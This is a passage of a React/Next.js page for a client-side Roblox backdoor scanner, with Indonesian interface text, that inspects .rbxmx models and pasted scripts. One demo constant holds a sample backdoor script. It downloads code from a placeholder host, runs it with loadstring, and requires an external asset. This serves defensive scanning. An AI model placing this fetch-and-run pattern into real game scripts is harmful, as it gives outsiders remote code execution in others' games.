"use client";

import React, { useMemo, useRef, useState } from "react";
import Link from "next/link";
import {
  ArrowLeft,
  Check,
  ChevronDown,
  ChevronRight,
  ClipboardPaste,
  Copy,
  Download,
  Eraser,
  FileSearch,
  FileUp,
  ListTree,
  ScanSearch,
  Search,
  ShieldAlert,
  ShieldCheck,
  Sparkles,
  TriangleAlert,
  X,
} from "lucide-react";
import {
  formatRbxmx,
  looksLikeBinaryRbxm,
  parseRbxmx,
  removeFlaggedScripts,
  scanPastedScript,
  scanRbxmx,
  SCRIPT_CLASSES,
  SAMPLE_RBXMX_NAME,
  SAMPLE_RBXMX_XML,
  type PastedScriptReport,
  type RbxmxDocument,
  type RbxmxInstance,
  type Severity,
  type Verdict,
} from "@/lib/rbxmx";

const MAX_FILE_BYTES = 15 * 1024 * 1024;
const MAX_PASTE_CHARS = 200_000;

const PASTE_CLASSES = ["Script", "LocalScript", "ModuleScript"] as const;

const SAMPLE_PASTE_SUSPICIOUS = `-- Script nemu di model gratisan, namanya aneh
local HttpService = game:GetService("HttpService")
local payload = HttpService:GetAsync("https://situs-aneh.example/payload.txt")
loadstring(payload)()
require(1234567890)`;

const SAMPLE_PASTE_CLEAN = `-- Pintu toko: buka-tutup saat disentuh pemain
local pintu = script.Parent
local terbuka = false
local debounce = false

pintu.Touched:Connect(function(hit)
	if debounce then return end
	local humanoid = hit.Parent and hit.Parent:FindFirstChildOfClass("Humanoid")
	if not humanoid then return end
	debounce = true
	terbuka = not terbuka
	pintu.Transparency = terbuka and 0.7 or 0
	pintu.CanCollide = not terbuka
	task.wait(1)
	debounce = false
end)`;

const PASTE_VERDICT_TEXT: Record<Verdict, string> = {
  aman: "Scanner tidak menemukan pola backdoor yang dikenal di script yang kamu tempel ini. Tetap bukan jaminan 100% aman ya — scanner ini berbasis pola.",
  "hati-hati":
    "Ada pola yang bisa sah tapi juga sering dipakai backdoor. Baca temuan di bawah dan putuskan sendiri sebelum script ini jalan di game kamu.",
  bahaya:
    "Ada pola khas backdoor (mis. require ke asset luar / loadstring). Jangan jalankan script ini di game kamu sebelum kamu paham betul isinya — paling aman hapus script-nya dari model.",
};

const VERDICT_CONFIG: Record<
  Verdict,
  { label: string; chip: string; panel: string; text: string }
> = {
  aman: {
    label: "Tidak ada pola mencurigakan",
    chip: "bg-emerald-300 text-neutral-950",
    panel: "border-emerald-700/50 bg-emerald-50",
    text: "Scanner tidak menemukan pola backdoor yang dikenal di script model ini. Tetap bukan jaminan 100% aman ya — scanner ini berbasis pola.",
  },
  "hati-hati": {
    label: "Ada yang perlu dicek manual",
    chip: "bg-amber-300 text-neutral-950",
    panel: "border-amber-700/50 bg-amber-50",
    text: "Ada pola yang bisa sah tapi juga sering dipakai backdoor. Baca temuan di bawah dan putuskan sendiri sebelum model ini masuk game kamu.",
  },
  bahaya: {
    label: "Pola backdoor terdeteksi",
    chip: "bg-rose-300 text-neutral-950",
    panel: "border-rose-700/50 bg-rose-50",
    text: "Ada pola khas backdoor (mis. require ke asset luar / loadstring). Jangan masukkan model ini ke game sebelum script ter-flag dibuang atau kamu paham betul isinya.",
  },
};

const SEVERITY_LABEL: Record<Severity, string> = {
  bahaya: "BAHAYA",
  "hati-hati": "HATI-HATI",
  info: "INFO",
};

const SEVERITY_CHIP: Record<Severity, string> = {
  bahaya: "bg-rose-300 text-neutral-950",
  "hati-hati": "bg-amber-300 text-neutral-950",
  info: "bg-[#38bdf8] text-neutral-950",
};

function formatBytes(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(2)} MB`;
}

function downloadText(filename: string, text: string) {
  const blob = new Blob([text], { type: "application/xml;charset=utf-8" });
  const url = URL.createObjectURL(blob);
  const anchor = document.createElement("a");
  anchor.href = url;
  anchor.download = filename;
  anchor.click();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

interface TreeNodeProps {
  instance: RbxmxInstance;
  depth: number;
  expanded: Set<number>;
  selectedId: number | null;
  flagged: Set<number>;
  onToggle: (id: number) => void;
  onSelect: (id: number) => void;
}

function TreeNode({
  instance,
  depth,
  expanded,
  selectedId,
  flagged,
  onToggle,
  onSelect,
}: TreeNodeProps) {
  const hasChildren = instance.children.length > 0;
  const isOpen = expanded.has(instance.id);
  const isScript = SCRIPT_CLASSES.has(instance.className);
  const isFlagged = flagged.has(instance.id);
  const displayName = instance.name.trim() ? instance.name : instance.className;

  return (
    <div>
      <div
        className={`flex items-center gap-1.5 rounded-lg px-1.5 py-1 text-[13px] ${
          selectedId === instance.id
            ? "bg-[#38bdf8]/25 outline outline-2 outline-[#0369a1]/50"
            : "hover:bg-[#e8e2d4]/70"
        }`}
        style={{ marginLeft: depth * 16 }}
      >
        {hasChildren ? (
          <button
            type="button"
            onClick={() => onToggle(instance.id)}
            className="shrink-0 rounded p-0.5 text-neutral-500 hover:text-neutral-950"
            aria-label={isOpen ? `Tutup ${displayName}` : `Buka ${displayName}`}
          >
            {isOpen ? (
              <ChevronDown className="h-3.5 w-3.5" />
            ) : (
              <ChevronRight className="h-3.5 w-3.5" />
            )}
          </button>
        ) : (
          <span className="w-[18px] shrink-0" />
        )}
        <button
          type="button"
          onClick={() => onSelect(instance.id)}
          className="flex min-w-0 flex-1 items-center gap-2 text-left"
        >
          <span
            className={`min-w-0 truncate font-bold ${
              isFlagged ? "text-rose-700" : "text-neutral-900"
            }`}
          >
            {displayName}
          </span>
          <span
            className={`shrink-0 rounded border px-1.5 py-px font-mono text-[10px] font-bold ${
              isScript
                ? "border-[#171717] bg-[#171717] text-[#faf6ee]"
                : "border-neutral-300 bg-white text-neutral-500"
            }`}
          >
            {instance.className}
          </span>
          {isFlagged && (
            <TriangleAlert className="h-3.5 w-3.5 shrink-0 text-rose-700" />
          )}
        </button>
      </div>
      {hasChildren && isOpen && (
        <div>
          {instance.children.map((child) => (
            <TreeNode
              key={child.id}
              instance={child}
              depth={depth + 1}
              expanded={expanded}
              selectedId={selectedId}
              flagged={flagged}
              onToggle={onToggle}
              onSelect={onSelect}
            />
          ))}
        </div>
      )}
    </div>
  );
}

export default function RbxmxInspectorPage() {
  const [doc, setDoc] = useState<RbxmxDocument | null>(null);
  const [fileMeta, setFileMeta] = useState<{ name: string; size: number } | null>(
    null,
  );
  const [error, setError] = useState<string | null>(null);
  const [dragging, setDragging] = useState(false);
  const [query, setQuery] = useState("");
  const [selectedId, setSelectedId] = useState<number | null>(null);
  const [expanded, setExpanded] = useState<Set<number>>(new Set());
  const fileInputRef = useRef<HTMLInputElement>(null);

  // Mode tempel script
  const [mode, setMode] = useState<"file" | "tempel">("file");
  const [pasteSource, setPasteSource] = useState("");
  const [pasteClass, setPasteClass] = useState<string>("Script");
  const [pasteName, setPasteName] = useState("");
  const [pasteReport, setPasteReport] = useState<PastedScriptReport | null>(null);
  const [pasteError, setPasteError] = useState<string | null>(null);
  const [reportCopied, setReportCopied] = useState(false);

  const pasteLines = pasteSource === "" ? 0 : pasteSource.split("\n").length;
  const pasteTooBig = pasteSource.length > MAX_PASTE_CHARS;

  const runPasteScan = (source: string, className: string, name: string) => {
    setReportCopied(false);
    if (source.trim() === "") {
      setPasteReport(null);
      setPasteError(
        "Textarea-nya masih kosong. Tempel dulu isi script-nya ya — kosong bukan berarti aman, memang belum ada yang dicek.",
      );
      return;
    }
    if (source.length > MAX_PASTE_CHARS) {
      setPasteReport(null);
      setPasteError(
        `Script-nya kegedean (${source.length.toLocaleString("id-ID")} karakter, batas ${MAX_PASTE_CHARS.toLocaleString("id-ID")}). Script sebesar itu biasanya hasil obfuscator — itu sendiri tanda bahaya. Buat cek menyeluruh, pakai mode File .rbxmx.`,
      );
      return;
    }
    setPasteError(null);
    setPasteReport(scanPastedScript(source, className, name));
  };

  const loadPasteSample = (kind: "mencurigakan" | "bersih") => {
    const source =
      kind === "mencurigakan" ? SAMPLE_PASTE_SUSPICIOUS : SAMPLE_PASTE_CLEAN;
    const name =
      kind === "mencurigakan" ? "Contoh script mencurigakan" : "Contoh script bersih";
    setPasteSource(source);
    setPasteClass("Script");
    setPasteName(name);
    runPasteScan(source, "Script", name);
  };

  const clearPaste = () => {
    setPasteSource("");
    setPasteName("");
    setPasteReport(null);
    setPasteError(null);
    setReportCopied(false);
  };

  const copyPasteReport = async () => {
    if (!pasteReport) return;
    const lines = [
      `Laporan Backdoor Scanner CrestTools — ${pasteReport.name} [${pasteReport.className}]`,
      `Verdict: ${pasteReport.verdict.toUpperCase()} (${pasteReport.counts.bahaya} bahaya, ${pasteReport.counts["hati-hati"]} hati-hati, ${pasteReport.counts.info} info) dari ${pasteReport.sourceLines} baris`,
      "",
      ...(pasteReport.findings.length === 0
        ? ["Tidak ada pola mencurigakan yang dikenal."]
        : pasteReport.findings.map(
            (f) =>
              `- [${SEVERITY_LABEL[f.severity]}] ${f.title}${f.line !== null ? ` (baris ${f.line})` : ""}: ${f.explanation}`,
          )),
      "",
      "Catatan: satu script bersih bukan jaminan seluruh model aman. Scanner berbasis pola, bisa dilewati obfuscation berat. Cek menyeluruh pakai mode File .rbxmx di cresttools.my.id/tools/rbxmx-inspector",
    ];
    try {
      await navigator.clipboard.writeText(lines.join("\n"));
      setReportCopied(true);
    } catch {
      setPasteError("Browser menolak akses clipboard. Salin manual dari hasil di bawah ya.");
    }
  };

  const report = useMemo(() => (doc ? scanRbxmx(doc) : null), [doc]);
  const flaggedSet = useMemo(
    () => new Set(report?.flaggedInstanceIds ?? []),
    [report],
  );

  const parentById = useMemo(() => {
    const map = new Map<number, number>();
    if (!doc) return map;
    const walk = (instances: RbxmxInstance[], parentId: number | null) => {
      for (const inst of instances) {
        if (parentId !== null) map.set(inst.id, parentId);
        walk(inst.children, inst.id);
      }
    };
    walk(doc.instances, null);
    return map;
  }, [doc]);

  const selected = useMemo(
    () => doc?.allInstances.find((i) => i.id === selectedId) ?? null,
    [doc, selectedId],
  );

  const searchResults = useMemo(() => {
    if (!doc || query.trim() === "") return null;
    const q = query.trim().toLowerCase();
    return doc.allInstances
      .filter(
        (i) =>
          i.name.toLowerCase().includes(q) ||
          i.className.toLowerCase().includes(q) ||
          i.path.toLowerCase().includes(q),
      )
      .slice(0, 200);
  }, [doc, query]);

  const loadXml = (xml: string, name: string, size: number) => {
    try {
      const parsed = parseRbxmx(xml);
      setDoc(parsed);
      setFileMeta({ name, size });
      setError(null);
      setQuery("");
      setSelectedId(parsed.instances[0]?.id ?? null);
      const initial = new Set<number>();
      const openShallow = (instances: RbxmxInstance[], depth: number) => {
        if (depth > 1) return;
        for (const inst of instances) {
          initial.add(inst.id);
          openShallow(inst.children, depth + 1);
        }
      };
      openShallow(parsed.instances, 0);
      setExpanded(initial);
    } catch (err) {
      setDoc(null);
      setFileMeta(null);
      setError(
        err instanceof Error
          ? err.message
          : "File tidak bisa dibaca sebagai RBXMX.",
      );
    }
  };

  const loadFile = async (file: File) => {
    setError(null);
    if (file.size > MAX_FILE_BYTES) {
      setError(
        `File kegedean (${formatBytes(file.size)}). Batas tool ini ${formatBytes(MAX_FILE_BYTES)} biar browser kamu nggak keberatan.`,
      );
      return;
    }
    if (!/\.(rbxmx|rbxm|xml)$/i.test(file.name)) {
      setError(
        "Ekstensi file harus .rbxmx (atau .xml hasil export Studio). File lain tidak bisa dibedah di sini.",
      );
      return;
    }
    try {
      const buffer = await file.arrayBuffer();
      const head = new TextDecoder("iso-8859-1").decode(buffer.slice(0, 64));
      if (looksLikeBinaryRbxm(head)) {
        setError(
          "Ini file .rbxm biner, belum didukung. Di Roblox Studio: klik kanan model di Explorer → Save to File, lalu pilih format .rbxmx (XML). File hasil export itu yang dibuka di sini.",
        );
        return;
      }
      let text: string;
      try {
        text = new TextDecoder("utf-8", { fatal: true }).decode(buffer);
      } catch {
        setError(
          "Isi file bukan teks UTF-8, kemungkinan file biner. Export ulang dari Studio sebagai .rbxmx (XML) ya: klik kanan model → Save to File → pilih .rbxmx.",
        );
        return;
      }
      loadXml(text, file.name, file.size);
    } catch {
      setError("Browser gagal membaca file itu. Coba pilih ulang filenya ya.");
    }
  };

  const loadSample = () => {
    loadXml(
      SAMPLE_RBXMX_XML,
      SAMPLE_RBXMX_NAME,
      new Blob([SAMPLE_RBXMX_XML]).size,
    );
  };

  const clearAll = () => {
    setDoc(null);
    setFileMeta(null);
    setError(null);
    setQuery("");
    setSelectedId(null);
    setExpanded(new Set());
  };

  const toggleExpand = (id: number) => {
    setExpanded((prev) => {
      const next = new Set(prev);
      if (next.has(id)) next.delete(id);
      else next.add(id);
      return next;
    });
  };

  const selectAndReveal = (id: number) => {
    setSelectedId(id);
    setExpanded((prev) => {
      const next = new Set(prev);
      let current = parentById.get(id);
      while (current !== undefined) {
        next.add(current);
        current = parentById.get(current);
      }
      return next;
    });
  };

  const baseName = (fileMeta?.name ?? "model").replace(/\.(rbxmx|rbxm|xml)$/i, "");
  const verdict = report ? VERDICT_CONFIG[report.verdict] : null;

  return (
    <div className="min-h-screen bg-[#faf6ee] text-neutral-900 selection:bg-[#38bdf8] selection:text-neutral-950">
      <main className="mx-auto max-w-6xl px-4 py-10 sm:px-6 lg:px-8">
        <Link
          href="/tools"
          className="group mb-8 inline-flex items-center gap-2 text-xs font-mono text-neutral-600 transition-colors hover:text-[#0369a1]"
        >
          <ArrowLeft className="h-4 w-4 transition-transform group-hover:-translate-x-1" />
          Kembali ke Katalog Tools
        </Link>

        {/* Header */}
        <div className="mb-8 flex items-center gap-4">
          <div className="rounded-2xl border-2 border-[#171717] bg-[#38bdf8] p-3.5 shadow-[4px_4px_0_#171717]">
            <FileSearch className="h-8 w-8 text-[#171717]" />
          </div>
          <div>
            <div className="flex flex-wrap items-center gap-2">
              <h1 className="text-2xl font-black tracking-tight text-[#0369a1] sm:text-3xl">
                RBXMX Inspector
              </h1>
              <span className="rounded-md border border-[#0284c7]/30 bg-[#38bdf8]/15 px-2.5 py-0.5 font-mono text-[10px] font-bold text-[#0369a1]">
                BACKDOOR SCANNER · 100% CLIENT-SIDE
              </span>
            </div>
            <p className="mt-1 max-w-2xl text-xs leading-relaxed text-neutral-600 sm:text-sm">
              Bedah model <code>.rbxmx</code> sebelum masuk game: lihat tree
              instance + property-nya, dan scan semua script dari pola
              backdoor. Nemu satu script mencurigakan di Explorer? Tempel
              isinya di mode <strong>Tempel Script</strong>, nggak perlu export
              file. Semua diproses full di browser,{" "}
              <strong>tidak naik server</strong>.
            </p>
          </div>
        </div>

        {/* Tab mode */}
        <div
          role="tablist"
          aria-label="Mode scanner"
          className="mb-8 inline-flex rounded-2xl border-2 border-[#171717] bg-white p-1.5 shadow-[4px_4px_0_#171717]"
        >
          <button
            type="button"
            role="tab"
            aria-selected={mode === "file"}
            onClick={() => setMode("file")}
            className={`inline-flex items-center gap-2 rounded-xl px-4 py-2.5 text-xs font-extrabold transition-colors ${
              mode === "file"
                ? "bg-[#171717] text-[#faf6ee]"
                : "text-neutral-600 hover:text-[#0369a1]"
            }`}
          >
            <FileUp className="h-4 w-4" />
            File .rbxmx
          </button>
          <button
            type="button"
            role="tab"
            aria-selected={mode === "tempel"}
            onClick={() => setMode("tempel")}
            className={`inline-flex items-center gap-2 rounded-xl px-4 py-2.5 text-xs font-extrabold transition-colors ${
              mode === "tempel"
                ? "bg-[#171717] text-[#faf6ee]"
                : "text-neutral-600 hover:text-[#0369a1]"
            }`}
          >
            <ClipboardPaste className="h-4 w-4" />
            Tempel Script
          </button>
        </div>

        {mode === "tempel" && (
          <>
            <div className="grid grid-cols-1 gap-8 lg:grid-cols-12">
              <section className="crest-panel p-6 lg:col-span-7">
                <label
                  htmlFor="paste-source"
                  className="text-sm font-extrabold text-neutral-950"
                >
                  Tempel isi script-nya di sini
                </label>
                <textarea
                  id="paste-source"
                  value={pasteSource}
                  onChange={(e) => {
                    setPasteSource(e.target.value);
                    setPasteReport(null);
                    setPasteError(null);
                    setReportCopied(false);
                  }}
                  rows={16}
                  spellCheck={false}
                  placeholder={
                    "-- Salin semua isi script dari Studio, tempel di sini\n-- Contoh: local HttpService = game:GetService(\"HttpService\")"
                  }
                  className="mt-3 w-full resize-y rounded-2xl border-2 border-[#171717] bg-[#171717] p-4 font-mono text-xs leading-relaxed text-[#faf6ee] placeholder:text-neutral-500 focus:outline-none focus:ring-2 focus:ring-[#38bdf8]"
                />
                <div className="mt-2 flex flex-wrap items-center justify-between gap-2 font-mono text-[11px]">
                  <span className={pasteTooBig ? "font-bold text-rose-700" : "text-neutral-500"}>
                    {pasteLines.toLocaleString("id-ID")} baris ·{" "}
                    {pasteSource.length.toLocaleString("id-ID")} /{" "}
                    {MAX_PASTE_CHARS.toLocaleString("id-ID")} karakter
                  </span>
                  {pasteTooBig && (
                    <span className="font-bold text-rose-700">
                      Kegedean — script sebesar ini biasanya hasil obfuscator,
                      itu sendiri tanda bahaya.
                    </span>
                  )}
                </div>

                <div className="mt-5 grid grid-cols-1 gap-4 sm:grid-cols-2">
                  <div>
                    <span className="font-mono text-[11px] font-bold uppercase tracking-widest text-neutral-600">
                      Jenis script
                    </span>
                    <div className="mt-2 flex flex-wrap gap-2">
                      {PASTE_CLASSES.map((cls) => (
                        <button
                          key={cls}
                          type="button"
                          onClick={() => {
                            setPasteClass(cls);
                            setPasteReport(null);
                          }}
                          className={`rounded-xl border-2 px-3 py-2 font-mono text-[11px] font-bold transition-colors ${
                            pasteClass === cls
                              ? "border-[#171717] bg-[#38bdf8] text-neutral-950"
                              : "border-neutral-300 bg-white text-neutral-600 hover:border-[#0369a1] hover:text-[#0369a1]"
                          }`}
                        >
                          {cls}
                        </button>
                      ))}
                    </div>
                  </div>
                  <div>
                    <label
                      htmlFor="paste-name"
                      className="font-mono text-[11px] font-bold uppercase tracking-widest text-neutral-600"
                    >
                      Nama script (opsional)
                    </label>
                    <input
                      id="paste-name"
                      type="text"
                      value={pasteName}
                      onChange={(e) => {
                        setPasteName(e.target.value);
                        setPasteReport(null);
                      }}
                      placeholder="Mis. Script aneh di dalam Decal"
                      className="mt-2 w-full rounded-xl border-2 border-[#171717] bg-white px-3 py-2 text-[13px] text-neutral-950 placeholder:text-neutral-400 focus:outline-none focus:ring-2 focus:ring-[#38bdf8]"
                    />
                  </div>
                </div>

                <div className="mt-5 flex flex-wrap items-center gap-3">
                  <button
                    type="button"
                    onClick={() => runPasteScan(pasteSource, pasteClass, pasteName)}
                    className="crest-btn crest-btn-primary px-4 py-2.5 text-xs"
                  >
                    <ScanSearch className="h-4 w-4" />
                    Scan script ini
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPasteSample("mencurigakan")}
                    className="crest-btn px-4 py-2.5 text-xs"
                  >
                    <Sparkles className="h-4 w-4" />
                    Contoh mencurigakan
                  </button>
                  <button
                    type="button"
                    onClick={() => loadPasteSample("bersih")}
                    className="crest-btn px-4 py-2.5 text-xs"
                  >
                    <ShieldCheck className="h-4 w-4" />
                    Contoh bersih
                  </button>
                  {(pasteSource !== "" || pasteReport) && (
                    <button
                      type="button"
                      onClick={clearPaste}
                      className="inline-flex items-center gap-1.5 text-xs font-bold text-neutral-500 transition-colors hover:text-rose-700"
                    >
                      <X className="h-3.5 w-3.5" />
                      Bersihkan
                    </button>
                  )}
                </div>

                {pasteError && (
                  <p className="mt-4 flex items-start gap-2 rounded-xl border-2 border-rose-700/40 bg-rose-50 p-3 text-xs leading-relaxed text-rose-800">
                    <ShieldAlert className="mt-0.5 h-4 w-4 shrink-0" />
                    {pasteError}
                  </p>
                )}
              </section>

              <aside className="crest-panel h-fit p-6 lg:col-span-5">
                <h2 className="font-mono text-xs font-bold uppercase tracking-widest text-neutral-600">
                  Cara pakainya (buat pemula)
                </h2>
                <ol className="mt-3 list-decimal space-y-3 pl-5 text-[13px] leading-relaxed text-neutral-700">
                  <li>
                    Di Roblox Studio, cari script yang mencurigakan di panel{" "}
                    <strong>Explorer</strong>, lalu klik dua kali sampai isinya
                    kebuka.
                  </li>
                  <li>
                    Klik di dalam editornya, tekan{" "}
                    <code className="font-mono text-[#0369a1]">Ctrl+A</code>{" "}
                    lalu <code className="font-mono text-[#0369a1]">Ctrl+C</code>{" "}
                    buat menyalin semua isinya.
                  </li>
                  <li>
                    Tempel di kotak sebelah, pilih jenis script-nya, klik{" "}
                    <strong>Scan script ini</strong>. Vonisnya keluar pakai
                    bahasa manusia.
                  </li>
                </ol>
                <p className="mt-4 rounded-xl border-2 border-amber-700/40 bg-amber-50 p-3 text-xs leading-relaxed text-amber-900">
                  <strong>Penting:</strong> jangan jalankan model mencurigakan
                  di game live (atau tekan Play) sebelum dicek. Backdoor baru
                  bekerja saat game jalan — memeriksa isinya seperti ini aman,
                  script-nya tidak pernah dijalankan di sini dan tidak naik
                  server.
                </p>
              </aside>
            </div>

            {pasteReport && (
              <section
                className={`mt-10 rounded-2xl border-2 p-6 shadow-[6px_6px_0_#171717] ${VERDICT_CONFIG[pasteReport.verdict].panel}`}
              >
                <div className="flex flex-wrap items-center gap-3">
                  {pasteReport.verdict === "aman" ? (
                    <ShieldCheck className="h-7 w-7 text-emerald-700" />
                  ) : (
                    <ShieldAlert
                      className={`h-7 w-7 ${
                        pasteReport.verdict === "bahaya"
                          ? "text-rose-700"
                          : "text-amber-700"
                      }`}
                    />
                  )}
                  <h2 className="text-xl font-black tracking-tight text-neutral-950">
                    {VERDICT_CONFIG[pasteReport.verdict].label}
                  </h2>
                  <span
                    className={`rounded-full border-2 border-[#171717] px-2.5 py-0.5 font-mono text-[10px] font-bold ${VERDICT_CONFIG[pasteReport.verdict].chip}`}
                  >
                    {pasteReport.counts.bahaya} BAHAYA ·{" "}
                    {pasteReport.counts["hati-hati"]} HATI-HATI ·{" "}
                    {pasteReport.counts.info} INFO
                  </span>
                  <button
                    type="button"
                    onClick={() => void copyPasteReport()}
                    className="crest-btn ml-auto px-3 py-2 text-xs"
                  >
                    {reportCopied ? (
                      <Check className="h-4 w-4" />
                    ) : (
                      <Copy className="h-4 w-4" />
                    )}
                    {reportCopied ? "Laporan tersalin" : "Salin laporan"}
                  </button>
                </div>
                <p className="mt-2 max-w-3xl text-[13px] leading-relaxed text-neutral-700">
                  {PASTE_VERDICT_TEXT[pasteReport.verdict]}
                </p>
                <p className="mt-2 font-mono text-[11px] text-neutral-500">
                  {pasteReport.name} [{pasteReport.className}] ·{" "}
                  {pasteReport.sourceLines} baris dicek ·{" "}
                  {pasteReport.findings.length} temuan
                </p>

                {pasteReport.findings.length === 0 ? (
                  <p className="mt-4 text-[13px] leading-relaxed text-neutral-600">
                    Tidak ada pola mencurigakan yang dikenal di script ini.
                  </p>
                ) : (
                  <div className="mt-4 space-y-3">
                    {pasteReport.findings.map((finding, idx) => (
                      <div
                        key={`${finding.patternId}-${idx}`}
                        className="rounded-xl border-2 border-neutral-300 bg-white p-4"
                      >
                        <span className="flex flex-wrap items-center gap-2">
                          <span
                            className={`rounded-full border-2 border-[#171717] px-2 py-px font-mono text-[10px] font-bold ${SEVERITY_CHIP[finding.severity]}`}
                          >
                            {SEVERITY_LABEL[finding.severity]}
                          </span>
                          <span className="text-sm font-extrabold text-neutral-950">
                            {finding.title}
                          </span>
                          {finding.line !== null && (
                            <span className="font-mono text-[11px] text-neutral-500">
                              baris {finding.line}
                            </span>
                          )}
                        </span>
                        {finding.excerpt && (
                          <code className="mt-2 block overflow-x-auto whitespace-pre rounded-lg bg-[#171717] px-3 py-2 font-mono text-[11px] text-[#faf6ee]">
                            {finding.excerpt}
                          </code>
                        )}
                        <span className="mt-2 block text-xs leading-relaxed text-neutral-600">
                          {finding.explanation}
                        </span>
                      </div>
                    ))}
                  </div>
                )}

                <p className="mt-5 rounded-xl border-2 border-amber-700/40 bg-amber-50 p-3 text-xs leading-relaxed text-amber-900">
                  <strong>Ingat ya:</strong> satu script bersih{" "}
                  <strong>bukan</strong> jaminan seluruh model aman — script
                  lain bisa nyempil di instance lain yang belum kamu cek.
                  Scanner pola ini juga bisa dilewati obfuscation berat. Buat
                  cek menyeluruh satu model, pakai mode{" "}
                  <button
                    type="button"
                    onClick={() => setMode("file")}
                    className="font-extrabold text-[#0369a1] underline"
                  >
                    File .rbxmx
                  </button>
                  .
                </p>
              </section>
            )}
          </>
        )}

        {mode === "file" && (
        <>
        <div className="grid grid-cols-1 gap-8 lg:grid-cols-12">
          {/* Upload */}
          <section className="crest-panel p-6 lg:col-span-7">
            <div
              role="button"
              tabIndex={0}
              onClick={() => fileInputRef.current?.click()}
              onKeyDown={(e) => {
                if (e.key === "Enter" || e.key === " ") {
                  e.preventDefault();
                  fileInputRef.current?.click();
                }
              }}
              onDragOver={(e) => {
                e.preventDefault();
                setDragging(true);
              }}
              onDragLeave={() => setDragging(false)}
              onDrop={(e) => {
                e.preventDefault();
                setDragging(false);
                const file = e.dataTransfer.files?.[0];
                if (file) void loadFile(file);
              }}
              className={`flex cursor-pointer flex-col items-center justify-center rounded-2xl border-2 border-dashed px-6 py-10 text-center transition-colors ${
                dragging
                  ? "border-[#0369a1] bg-[#38bdf8]/15"
                  : "border-neutral-400 bg-white hover:border-[#0369a1]"
              }`}
            >
              <FileUp className="h-10 w-10 text-[#0369a1]" />
              <p className="mt-3 text-sm font-extrabold text-neutral-950">
                Tarik file .rbxmx ke sini, atau klik buat pilih
              </p>
              <p className="mt-1 font-mono text-[11px] text-neutral-500">
                Maks {formatBytes(MAX_FILE_BYTES)} · diproses lokal di browser
              </p>
              <input
                ref={fileInputRef}
                type="file"
                accept=".rbxmx,.rbxm,.xml"
                className="hidden"
                onChange={(e) => {
                  const file = e.target.files?.[0];
                  if (file) void loadFile(file);
                  e.target.value = "";
                }}
              />
            </div>

            <div className="mt-5 flex flex-wrap items-center gap-3">
              <button
                type="button"
                onClick={loadSample}
                className="crest-btn crest-btn-primary px-4 py-2.5 text-xs"
              >
                <Sparkles className="h-4 w-4" />
                Coba contoh model mencurigakan
              </button>
              {doc && (
                <button
                  type="button"
                  onClick={clearAll}
                  className="inline-flex items-center gap-1.5 text-xs font-bold text-neutral-500 transition-colors hover:text-rose-700"
                >
                  <X className="h-3.5 w-3.5" />
                  Bersihkan
                </button>
              )}
              {fileMeta && (
                <span className="font-mono text-[11px] text-neutral-500">
                  {fileMeta.name} · {formatBytes(fileMeta.size)}
                </span>
              )}
            </div>

            {error && (
              <p className="mt-4 flex items-start gap-2 rounded-xl border-2 border-rose-700/40 bg-rose-50 p-3 text-xs leading-relaxed text-rose-800">
                <ShieldAlert className="mt-0.5 h-4 w-4 shrink-0" />
                {error}
              </p>
            )}
          </section>

          {/* Penjelasan */}
          <aside className="crest-panel h-fit p-6 lg:col-span-5">
            <h2 className="font-mono text-xs font-bold uppercase tracking-widest text-neutral-600">
              Cara dapat file .rbxmx
            </h2>
            <div className="mt-3 space-y-3 text-[13px] leading-relaxed text-neutral-700">
              <p>
                Di Roblox Studio, klik kanan model di Explorer →{" "}
                <strong>Save to File</strong> → pilih format{" "}
                <code className="font-mono text-[#0369a1]">.rbxmx</code>{" "}
                (XML). Format <code className="font-mono">.rbxm</code> biner
                belum didukung tool ini.
              </p>
              <p>
                Scanner menandai pola khas backdoor:{" "}
                <code className="font-mono text-[#0369a1]">require(assetId)</code>{" "}
                ke luar model, <code className="font-mono text-[#0369a1]">loadstring</code>,
                HttpService, prompt pembelian, script tersembunyi, sampai kode
                ter-obfuscate.
              </p>
              <p className="rounded-xl border border-neutral-300 bg-[#faf6ee] p-3 text-xs text-neutral-600">
                Jujur-jujuran: ini scanner pola, bukan jaminan aman. False
                positive mungkin (HttpService bisa sah buat webhook), dan kode
                yang dimuat dari asset luar tidak ikut ter-scan karena memang
                tidak ada di file ini. Source script tidak pernah dijalankan
                di sini.
              </p>
            </div>
          </aside>
        </div>

        {doc && report && verdict && (
          <>
            {/* Verdict + statistik */}
            <section
              className={`mt-10 rounded-2xl border-2 p-6 shadow-[6px_6px_0_#171717] ${verdict.panel}`}
            >
              <div className="flex flex-wrap items-center gap-3">
                {report.verdict === "aman" ? (
                  <ShieldCheck className="h-7 w-7 text-emerald-700" />
                ) : (
                  <ShieldAlert
                    className={`h-7 w-7 ${
                      report.verdict === "bahaya"
                        ? "text-rose-700"
                        : "text-amber-700"
                    }`}
                  />
                )}
                <h2 className="text-xl font-black tracking-tight text-neutral-950">
                  {verdict.label}
                </h2>
                <span
                  className={`rounded-full border-2 border-[#171717] px-2.5 py-0.5 font-mono text-[10px] font-bold ${verdict.chip}`}
                >
                  {report.counts.bahaya} BAHAYA · {report.counts["hati-hati"]}{" "}
                  HATI-HATI · {report.counts.info} INFO
                </span>
              </div>
              <p className="mt-2 max-w-3xl text-[13px] leading-relaxed text-neutral-700">
                {verdict.text}
              </p>
              <div className="mt-4 flex flex-wrap gap-2 font-mono text-[11px] font-bold text-neutral-700">
                <span className="rounded-lg border border-neutral-300 bg-white px-2.5 py-1">
                  {doc.allInstances.length} instance
                </span>
                <span className="rounded-lg border border-neutral-300 bg-white px-2.5 py-1">
                  {doc.scriptCount} script
                </span>
                <span className="rounded-lg border border-neutral-300 bg-white px-2.5 py-1">
                  {doc.classCounts.length} class berbeda
                </span>
                {doc.classCounts.slice(0, 8).map((entry) => (
                  <button
                    key={entry.className}
                    type="button"
                    onClick={() => setQuery(entry.className)}
                    className="rounded-lg border border-neutral-300 bg-[#faf6ee] px-2.5 py-1 transition-colors hover:border-[#0369a1] hover:text-[#0369a1]"
                    title={`Cari semua ${entry.className}`}
                  >
                    {entry.className} ×{entry.count}
                  </button>
                ))}
              </div>
            </section>

            {/* Temuan + inventaris script */}
            <section className="crest-panel mt-8 p-6">
              <h2 className="flex items-center gap-2 text-lg font-black tracking-tight text-[#0369a1]">
                <ShieldAlert className="h-5 w-5" />
